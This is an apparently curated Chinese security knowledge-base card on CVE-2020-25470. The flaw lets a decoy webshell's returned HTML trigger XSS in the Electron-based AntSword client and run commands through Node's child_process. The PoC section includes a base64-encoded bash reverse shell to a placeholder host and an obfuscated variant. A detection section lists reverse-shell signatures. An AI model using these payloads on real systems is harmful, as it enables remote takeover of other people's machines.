---
id: web-generic-xss-antsword-webshell-response-electron-rce
title: 蚁剑（AntSword）客户端反制：恶意 webshell 返回页在客户端渲染触发 XSS，借 Electron Node 能力执行命令（CVE-2020-25470 等）
type: scenario
domain: web
path: web/generic/xss
technique: antsword-client-xss-electron-rce
tags:
- xss
- electron
- nodeintegration
- antsword
- counterattack
- webshell
- rce
- client-side
- red-team
cve:
- CVE-2020-25470
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-17'
affected_versions: AntSword <= 2.1.6；AntSword 2.1.8.1（CVE-2020-25470）；< 2.1（历史 issue）
verification:
  verified_by: verifier-V882
  verified_at: '2026-11-17T00:38:14+08:00'
  notes: '已对照9716原文与17张图核对：原文蚁剑反制条目为 <=v2.1.6 反向RCE（issue 255，String.fromCharCode 混淆载荷）、View Site RCE issue 256/CVE-2020-25470 标注 AntSword Ver: 2.1.8.1（document.cookie 注入+require child_process base64 反弹，卡内PoC逐字一致）、issue 147/150/151/153 影响<V2.1/<2.1（历史 issue），affected_versions 标记与原文一致；卡内对 View Site 渲染与 Electron Node 能力的描述为合理归纳，confidence medium 适当。dedup：与 Goby X-Powered-By 反制卡为不同客户端/入口（cos 0.87 related），与 Electron nodeIntegration 通用卡为原理层，判 new 成立。未验证点：未实际用受影响版本蚁剑复现。'
url: /docs/web/generic/xss/web-generic-xss-antsword-webshell-response-electron-rce/
draft: false
kb_aliases:
- AntSword 反制
- 蚁剑反杀
- CVE-2020-25470
- AntSword View Site XSS
- 蚁剑反向 RCE
- webshell 管理器客户端 XSS
---

## 一句话结论

蚁剑（AntSword）是基于 Electron 的 webshell 管理客户端，部分版本在「View Site / 响应渲染」等界面把 webshell 返回内容当作 HTML 渲染且渲染进程可访问 Node；防守方在自己的蜜罐/假 webshell 上返回带 `<img onerror>` / `<script>` 的页面，红队操作员用蚁剑连接并查看时即触发 XSS，通过 `require('child_process').exec()` 在其工作机上执行命令（CVE-2020-25470 等），实现「被控站反杀 webshell 管理器」。

## 原理

- 蚁剑客户端基于 Electron，旧版渲染进程默认开启 nodeIntegration，页面内 JS 可直接 `require('child_process')`，等价于操作系统命令执行。
- 蚁剑在「View Site」与响应内容展示等场景中把远端（被控站点/webshell 服务端）返回的 HTML 直接渲染，未做充分转义；被控站点内容对客户端而言是不可信输入。
- 攻击者在自己的假 webshell/蜜罐页返回恶意 HTML：`<img src=1 onerror="eval(String.fromCharCode(...))">`（v2.1.6 及以下的反向 RCE）或利用 View Site 的 cookie 注入 `<script>document.cookie="a=<img src=x onerror='require(\"child_process\").exec(\"...\")'>"</script>`（CVE-2020-25470，2.1.8.1）。
- 命令被 Node 的 child_process 执行，反弹 shell 常用 `echo <base64> | base64 -d | bash` 形式，最终获得操作员主机 shell。

## 触发条件

- 红队操作员使用受影响版本的蚁剑连接由防守方控制/可影响内容的 webshell（蜜罐、假马、被反制的站点）。
- 操作员在蚁剑中打开 View Site 或查看响应渲染，触发恶意 HTML。
- 客户端渲染进程开启 Node 能力（旧版默认）。

## 利用步骤

1. 在防守方可控的 webshell/站点返回内容中插入 XSS 载荷（页面主体、错误信息、站点首页均可）。
2. 诱导或等待红队用蚁剑连接该 webshell（蜜罐投喂、被控资产伪装）。
3. 操作员点击 View Site/查看响应时脚本执行，`require('child_process').exec` 运行反弹 shell 命令。
4. 攻击者监听端口收到操作员主机 shell，进一步取证/控制。

## PoC

View Site 反制（CVE-2020-25470，2.1.8.1）：

```html
<script>document.cookie="a=<img src=x onerror='require(\"child_process\").exec(\"echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMjcuMC4wLjEvMjMzMyAwPiYxCg== | base64 -d | bash\")'/>"</script>
```

v2.1.6 及以下反向 RCE（原文为混淆后的等价载荷）：

```html
<img src=1 onerror="eval(String.fromCharCode(/* 解码后为 require('child_process').exec(...) 反弹命令 */))" style="display:none;"/>
```

## 变体与关联

- 通用原理：[[web-generic-xss-electron-nodeintegration-renderer-rce]]（Electron 渲染进程 XSS → require child_process）。
- 同类客户端反制：[[web-generic-xss-goby-xpoweredby-header-xss-import-node-rce]]（扫描器反杀）。
- 版本线：文章列出蚁剑历史 RCE/XSS issue（#147/#150/#151/#153/#166 等，影响 <2.1 等），核心均为客户端渲染不可信响应 + Node 能力。
- 边界：新版蚁剑关闭 nodeIntegration/启用隔离后失效；操作员不打开 View Site、使用隔离虚拟机时影响降低。

## 检测与防御

- 工具侧：升级蚁剑；渲染远端内容前转义；关闭 nodeIntegration、启用 contextIsolation/sandbox，用 contextBridge 暴露最小 API。
- 操作员侧：在隔离虚拟机/专用攻击机运行 webshell 管理器并限制出网；不要对不可信 webshell 打开 View Site/浏览器渲染。
- 检测：webshell 响应中出现 `<img`、`onerror`、`require(`、`child_process`、base64 反弹命令特征；蚁剑主机出现异常子进程（bash -c、base64 -d | bash 等）。
